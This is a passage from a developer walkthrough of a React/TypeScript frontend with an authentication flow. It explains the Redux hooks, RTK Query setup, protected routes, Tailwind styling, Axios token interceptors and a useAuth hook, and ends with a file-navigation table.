Without custom hooks:
const dispatch = useDispatch();  // No type hints
const user = useSelector(state => state.auth.user);  // No type checking

With custom hooks:
const dispatch = useAppDispatch();  // TypeScript knows what actions exist
const user = useAppSelector(state => state.auth.user);  // Auto-complete!

Benefits:
- Type safety
- Auto-complete in IDE
- Catches errors at compile time
- Better IntelliSense
```

---

## D. RTK Query Setup

### File Location
```
client/src/services/api.ts
```

### Navigate
```bash
code client/src/services/api.ts
```

### Code Explanation

```typescript
import { createApi, fetchBaseQuery } from '@reduxjs/toolkit/query/react';

const API_BASE_URL = import.meta.env.VITE_API_URL || 'http://localhost:5000/api/v1';

// Base query with authentication
const baseQuery = fetchBaseQuery({
  baseUrl: API_BASE_URL,
  credentials: 'include',  // Send cookies
  prepareHeaders: (headers) => {
    const token = localStorage.getItem('accessToken');
    if (token) {
      headers.set('authorization', `Bearer ${token}`);
    }
    return headers;
  },
});

// Create API instance
export const apiSlice = createApi({
  reducerPath: 'api',
  baseQuery,
  tagTypes: ['Auth', 'User', 'Feedback'],
  endpoints: () => ({}),  // Endpoints added later
});
```

### How RTK Query Works

```
RTK Query = Automatic API caching + state management

No RTK Query:
const [user, setUser] = useState(null);
const [loading, setLoading] = useState(false);
const [error, setError] = useState(null);

useEffect(() => {
  setLoading(true);
  fetch('/api/user')
    .then(res => res.json())
    .then(data => {
      setUser(data);
      setLoading(false);
    })
    .catch(err => {
      setError(err);
      setLoading(false);
    });
}, []);

Issues:
- Boilerplate code
- No caching
- Manual error handling
- Refetching logic needed

With RTK Query:
const { data: user, isLoading, error } = useGetUserQuery();

Benefits:
- One line of code
- Automatic caching
- Built-in error handling
- Auto-refetch on demand
```

---

# 🛣️ 6. React Router & Protected Routes

## Overview
Router handles navigation. Protected routes require authentication.

---

## A. Router Setup

### File Location
```
client/src/routes/Router.tsx
```

### Navigate
```bash
code client/src/routes/Router.tsx
```

### Code Explanation

```typescript
import { createBrowserRouter } from 'react-router-dom';
import { Suspense, lazy } from 'react';
import { ROUTES } from '../constants/routes';

// Lazy load pages for code splitting
const Home = lazy(() => import('../pages/Home'));
const Login = lazy(() => import('../pages/Login'));
const Register = lazy(() => import('../pages/Register'));
const Dashboard = lazy(() => import('../pages/Dashboard'));
const NotFound = lazy(() => import('../pages/NotFound'));

// Fallback while loading
const LoadingFallback = () => (
  <div className="flex items-center justify-center min-h-screen">
    <div className="animate-spin rounded-full h-12 w-12 border-b-2 border-blue-500" />
  </div>
);

// Create router
export const router = createBrowserRouter([
  {
    path: ROUTES.HOME,
    element: <RootLayout />,
    children: [
      {
        index: true,
        element: (
          <Suspense fallback={<LoadingFallback />}>
            <Home />
          </Suspense>
        ),
      },
      {
        path: ROUTES.DASHBOARD,
        element: (
          <ProtectedRoute>
            <Suspense fallback={<LoadingFallback />}>
              <Dashboard />
            </Suspense>
          </ProtectedRoute>
        ),
      },
    ],
  },
  {
    element: <AuthLayout />,
    children: [
      {
        path: ROUTES.LOGIN,
        element: (
          <Suspense fallback={<LoadingFallback />}>
            <Login />
          </Suspense>
        ),
      },
      {
        path: ROUTES.REGISTER,
        element: (
          <Suspense fallback={<LoadingFallback />}>
            <Register />
          </Suspense>
        ),
      },
    ],
  },
  {
    path: ROUTES.NOT_FOUND,
    element: (
      <Suspense fallback={<LoadingFallback />}>
        <NotFound />
      </Suspense>
    ),
  },
]);
```

### Route Structure

```
/                        RootLayout
├── / (index)           Home page
└── /dashboard          Dashboard (protected)

/login                  AuthLayout
├── Login page
└── /register           Register page

/*                      NotFound page
```

---

## B. Protected Route Wrapper

### File Location
```
client/src/routes/ProtectedRoute.tsx
```

### Navigate
```bash
code client/src/routes/ProtectedRoute.tsx
```

### Code Explanation

```typescript
import { Navigate } from 'react-router-dom';
import { useAppSelector } from '../app/hooks';
import { ROUTES } from '../constants/routes';

interface ProtectedRouteProps {
  children: React.ReactNode;
  requiredRole?: string[];
}

const ProtectedRoute = ({ children, requiredRole }: ProtectedRouteProps) => {
  // Get auth state from Redux
  const { isAuthenticated, user } = useAppSelector((state) => state.auth);

  // 1. Check if authenticated
  if (!isAuthenticated) {
    return <Navigate to={ROUTES.LOGIN} replace />;
  }

  // 2. Check role if required
  if (requiredRole && user && !requiredRole.includes(user.role)) {
    return <Navigate to={ROUTES.HOME} replace />;
  }

  // 3. Allow access
  return <>{children}</>;
};

export default ProtectedRoute;
```

### Protection Flow

```
User tries to access: /dashboard

1. ProtectedRoute checks Redux state
   isAuthenticated = false?
   ↓
   YES → Redirect to /login
   ↓
   NO → Continue

2. Check role requirement
   requiredRole = ['admin']?
   user.role = 'user'?
   ↓
   YES → Redirect to /
   ↓
   NO → Continue

3. Render component
   <Dashboard />
```

### Usage Examples

```typescript
// Basic protection (any authenticated user)
<ProtectedRoute>
  <Dashboard />
</ProtectedRoute>

// Role-based (admin only)
<ProtectedRoute requiredRole={['admin']}>
  <AdminPanel />
</ProtectedRoute>

// Multiple roles (admin or interviewer)
<ProtectedRoute requiredRole={['admin', 'interviewer']}>
  <ManagementPanel />
</ProtectedRoute>
```

---

## C. Route Constants

### File Location
```
client/src/constants/routes.ts
```

### Code Explanation

```typescript
export const ROUTES = {
  // Public routes
  HOME: '/',
  LOGIN: '/login',
  REGISTER: '/register',
  FORGOT_PASSWORD: '/forgot-password',

  // Protected routes
  DASHBOARD: '/dashboard',
  PROFILE: '/profile',
  SETTINGS: '/settings',
  FEEDBACK: '/feedback',

  // Not found
  NOT_FOUND: '*',
};

export const PUBLIC_ROUTES = [
  ROUTES.HOME,
  ROUTES.LOGIN,
  ROUTES.REGISTER,
  ROUTES.FORGOT_PASSWORD,
];
```

### Why Centralize Routes?

```
Without:
<Link to="/dashboard">
  Go to dashboard
</Link>

navigate('/dashboard');

Issues:
- Typos: /dashbaord vs /dashboard
- Hard to find all references
- Hard to rename routes

With:
<Link to={ROUTES.DASHBOARD}>
  Go to dashboard
</Link>

navigate(ROUTES.DASHBOARD);

Benefits:
- No typos (TypeScript checks)
- Easy to find references
- Rename once, updates everywhere
```

---

# 🎨 7. Tailwind CSS

## Overview
Tailwind = utility-first CSS framework. Write styling inline with classes.

---

## A. Configuration

### File Location
```
client/tailwind.config.js
```

### Navigate
```bash
code client/tailwind.config.js
```

### Code Explanation

```javascript
export default {
  content: [
    './index.html',
    './src/**/*.{js,ts,jsx,tsx}',  // Scan these files for classes
  ],
  theme: {
    extend: {
      colors: {
        primary: '#3b82f6',     // Custom primary color
        secondary: '#10b981',   // Custom secondary color
      },
      spacing: {
        128: '32rem',  // Add custom spacing size
      },
      borderRadius: {
        xl: '0.75rem',  // Custom border radius
      },
    },
  },
  plugins: [
    require('@tailwindcss/forms'),  // Pre-styled forms
  ],
};
```

---

## B. Usage Examples

### File Location (Examples in)
```
client/src/pages/Login.tsx
client/src/pages/Register.tsx
client/src/components/Header.tsx
client/src/pages/Home.tsx
```

### Common Patterns

**1. Container & Layout**
```jsx
// Centered container
<div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">

// Full height flex center
<div className="flex items-center justify-center min-h-screen">

// Grid layout
<div className="grid grid-cols-1 md:grid-cols-3 gap-6">
  <div>Card 1</div>
  <div>Card 2</div>
  <div>Card 3</div>
</div>
```

**2. Buttons**
```jsx
// Primary button
<button className="px-8 py-3 bg-blue-600 text-white rounded-lg font-semibold hover:bg-blue-700 transition">
  Login
</button>

// Secondary button (outline)
<button className="px-8 py-3 border-2 border-blue-600 text-blue-600 rounded-lg font-semibold hover:bg-blue-50 transition">
  Sign Up
</button>

// Disabled state
<button disabled className="... disabled:opacity-50">
  Save
</button>
```

**3. Forms**
```jsx
<div>
  <label className="block text-sm font-medium text-gray-700 mb-2">
    Email
  </label>
  <input
    type="email"
    className="w-full px-4 py-2 border border-gray-300 rounded-lg focus:outline-none focus:ring-2 focus:ring-blue-500"
  />
</div>
```

**4. Cards**
```jsx
<div className="bg-white rounded-lg shadow-lg p-6">
  <h3 className="text-lg font-semibold text-gray-900 mb-2">
    Title
  </h3>
  <p className="text-gray-600">
    Content here
  </p>
</div>
```

**5. Responsive Design**
```jsx
// Stack on mobile, side-by-side on tablet+
<div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">

// Responsive text
<h1 className="text-2xl md:text-4xl lg:text-5xl">
  Responsive Heading
</h1>

// Responsive padding
<div className="px-4 md:px-6 lg:px-8 py-4 md:py-8">
```

---

## C. CSS Imports

### File Location
```
client/src/index.css
```

### Code Explanation

```css
@tailwind base;
@tailwind components;
@tailwind utilities;

* {
  margin: 0;
  padding: 0;
  box-sizing: border-box;
}

html {
  scroll-behavior: smooth;  /* Smooth scrolling */
}

body {
  font-family: system-ui, -apple-system, sans-serif;
  -webkit-font-smoothing: antialiased;
  -moz-osx-font-smoothing: grayscale;
}

#root {
  width: 100%;
  min-height: 100vh;
}

/* Custom scrollbar */
::-webkit-scrollbar {
  width: 8px;
}

::-webkit-scrollbar-track {
  background: #f1f1f1;
}

::-webkit-scrollbar-thumb {
  background: #888;
  border-radius: 4px;
}

::-webkit-scrollbar-thumb:hover {
  background: #555;
}
```

### PostCSS Configuration

### File Location
```
client/postcss.config.js
```

### Code Explanation

```javascript
export default {
  plugins: {
    tailwindcss: {},     // Tailwind CSS
    autoprefixer: {},    // Auto browser prefixes
  },
};
```

---

# 🔌 8. Axios Interceptors

## Overview
Interceptors are middleware that process requests/responses automatically.

---

## A. Axios Instance Setup

### File Location
```
client/src/services/axiosInstance.ts
```

### Navigate
```bash
code client/src/services/axiosInstance.ts
```

### Code Explanation

```typescript
import axios, { AxiosInstance, AxiosError, InternalAxiosRequestConfig } from 'axios';

const API_BASE_URL = import.meta.env.VITE_API_URL || 'http://localhost:5000/api/v1';

// Create axios instance
const axiosInstance: AxiosInstance = axios.create({
  baseURL: API_BASE_URL,
  timeout: 10000,                     // 10 second timeout
  headers: {
    'Content-Type': 'application/json',
  },
  withCredentials: true,              // Send cookies
});

// ============================================
// REQUEST INTERCEPTOR
// ============================================
axiosInstance.interceptors.request.use(
  (config: InternalAxiosRequestConfig) => {
    // 1. Get token from localStorage
    const token = localStorage.getItem('accessToken');
    
    // 2. Add to Authorization header
    if (token && config.headers) {
      config.headers.Authorization = `Bearer ${token}`;
    }
    
    return config;  // Return modified config
  },
  (error: AxiosError) => {
    return Promise.reject(error);  // Handle error
  }
);

// ============================================
// RESPONSE INTERCEPTOR
// ============================================
axiosInstance.interceptors.response.use(
  (response) => response,  // Successful response, pass through
  (error: AxiosError) => {
    // 1. Check if 401 (Unauthorized)
    if (error.response?.status === 401) {
      localStorage.removeItem('accessToken');  // Clear stored token
      window.location.href = '/login';         // Redirect to login
    }
    
    return Promise.reject(error);  // Pass error to caller
  }
);

export default axiosInstance;
```

### Interceptor Flow

```
REQUEST FLOW:
Component makes request
    ↓
axios.get('/api/users')
    ↓
Request Interceptor
  ├─ Get token from localStorage
  ├─ Add to Authorization header
  │  Header: "Authorization: Bearer eyJhbGc..."
  └─ Send request
    ↓
Server receives request with token
    ↓
Server responds

RESPONSE FLOW:
Server sends response
    ↓
Response Interceptor
  ├─ Check status code
  │  401 (Unauthorized)?
  │  ├─ Yes: Remove token, redirect to /login
  │  └─ No: Pass response through
  └─ Return to component
    ↓
Component receives data
```

---

## B. Usage Example

### In Components

```typescript
import axiosInstance from '@/services/axiosInstance';

const LoginComponent = () => {
  const handleLogin = async (email: string, password: string) => {
    try {
      // 1. Request Interceptor runs:
      //    - Gets token from localStorage
      //    - Adds to header
      const response = await axiosInstance.post('/auth/login', {
        email,
        password,
      });
      
      // 2. Response Interceptor runs:
      //    - Checks status
      //    - Returns data
      console.log(response.data.user);
      
    } catch (error) {
      console.error(error.response?.data?.message);
    }
  };
  
  return (
    <button onClick={() => handleLogin('user@example.com', 'pass123')}>
      Login
    </button>
  );
};
```

---

## C. Custom useAuth Hook

### File Location
```
client/src/hooks/useAuth.ts
```

### Navigate
```bash
code client/src/hooks/useAuth.ts
```

### Code Explanation

```typescript
import { useCallback } from 'react';
import { useAppDispatch, useAppSelector } from '../app/hooks';
import axiosInstance from '../services/axiosInstance';
import {
  loginStart,
  loginSuccess,
  loginFailure,
  registerStart,
  registerSuccess,
  registerFailure,
  logoutStart,
  logoutSuccess,
  logoutFailure,
  clearError,
} from '../features/auth/authSlice';
import { LoginCredentials, RegisterCredentials } from '../types/api';

export const useAuth = () => {
  const dispatch = useAppDispatch();
  
  // Get auth state from Redux
  const { user, token, isLoading, error, isAuthenticated } = useAppSelector(
    (state) => state.auth
  );

  // ============================================
  // LOGIN FUNCTION
  // ============================================
  const login = useCallback(
    async (credentials: LoginCredentials) => {
      try {
        // 1. Set loading state
        dispatch(loginStart());
        
        // 2. Make API request
        // Axios Interceptor adds token header automatically
        const response = await axiosInstance.post('/auth/login', credentials);
        
        // 3. Dispatch success action
        dispatch(loginSuccess(response.data.data));
        
      } catch (err: any) {
        // 4. Dispatch failure action with error message
        dispatch(loginFailure(err.response?.data?.message || 'Login failed'));
      }
    },
    [dispatch]
  );

  // ============================================
  // REGISTER FUNCTION
  // ============================================
  const register = useCallback(
    async (credentials: RegisterCredentials) => {
      try {
        dispatch(registerStart());
        const response = await axiosInstance.post('/auth/register', credentials);
        dispatch(registerSuccess(response.data.data));
      } catch (err: any) {
        dispatch(registerFailure(err.response?.data?.message || 'Registration failed'));
      }
    },
    [dispatch]
  );

  // ============================================
  // LOGOUT FUNCTION
  // ============================================
  const logout = useCallback(async () => {
    try {
      dispatch(logoutStart());
      // Make logout request
      // Server will blacklist token in Redis
      await axiosInstance.post('/auth/logout');
      dispatch(logoutSuccess());
    } catch (err: any) {
      dispatch(logoutFailure(err.response?.data?.message || 'Logout failed'));
    }
  }, [dispatch]);

  // Return hook interface
  return {
    user,
    token,
    isLoading,
    error,
    isAuthenticated,
    login,
    register,
    logout,
    clearError: () => dispatch(clearError()),
  };
};
```

### Usage in Components

```typescript
const LoginPage = () => {
  const { login, isLoading, error } = useAuth();

  const handleSubmit = async (e) => {
    e.preventDefault();
    await login({
      email: 'user@example.com',
      password: 'password123'
    });
  };

  return (
    <form onSubmit={handleSubmit}>
      {error && <div className="text-red-500">{error}</div>}
      <input name="email" type="email" required />
      <input name="password" type="password" required />
      <button disabled={isLoading}>
        {isLoading ? 'Logging in...' : 'Login'}
      </button>
    </form>
  );
};
```

---

# 📋 Quick Navigation Reference

## Backend Files

| What | Path | Command |
|------|------|---------|
| User Model | `server/src/models/User.js` | `code server/src/models/User.js` |
| Auth Controller | `server/src/controllers/authController.js` | `code server/src/controllers/authController.js` |
| Auth Middleware | `server/src/middleware/auth.js` | `code server/src/middleware/auth.js` |
| Auth Routes | `server/src/routes/authRoutes.js` | `code server/src/routes/authRoutes.js` |
| App Setup | `server/src/app.js` | `code server/src/app.js` |
| Server Entry | `server/src/server.js` | `code server/src/server.js` |
| Error Handler | `server/src/middleware/errorHandler.js` | `code server/src/middleware/errorHandler.js` |
| Logger | `server/src/utils/logger.js` | `code server/src/utils/logger.js` |
| Constants | `server/src/config/constants.js` | `code server/src/config/constants.js` |

## Frontend Files

| What | Path | Command |
|------|------|---------|
| Redux Store | `client/src/app/store.ts` | `code client/src/app/store.ts` |
| Redux Hooks | `client/src/app/hooks.ts` | `code client/src/app/hooks.ts` |
| Auth Slice | `client/src/features/auth/authSlice.ts` | `code client/src/features/auth/authSlice.ts` |
| Router Setup | `client/src/routes/Router.tsx` | `code client/src/routes/Router.tsx` |
| Protected Route | `client/src/routes/ProtectedRoute.tsx` | `code client/src/routes/ProtectedRoute.tsx` |
| Axios Instance | `client/src/services/axiosInstance.ts` | `code client/src/services/axiosInstance.ts` |
| useAuth Hook | `client/src/hooks/useAuth.ts` | `code client/src/hooks/useAuth.ts` |
| Login Page | `client/src/pages/Login.tsx` | `code client/src/pages/Login.tsx` |
| Register Page | `client/src/pages/Register.tsx` | `code client/src/pages/Register.tsx` |
| Header | `client/src/components/Header.tsx` | `code client/src/components/Header.tsx` |
| Tailwind Config | `client/tailwind.config.js` | `code client/tailwind.config.js` |

---

# 🎯 Next Steps

Now that you understand the architecture:

1. **Test it**: Run `npm run dev:server` and `npm run dev:client`
2. **Try login**: Use Register then Login
3. **Read the code**: Open files and trace through the flow
4. **Modify**: Add a new field to User model
5. **Build features**: Add new API endpoints and pages

---

**Last Updated:** May 29, 2026
**Status:** Complete Explanation ✅
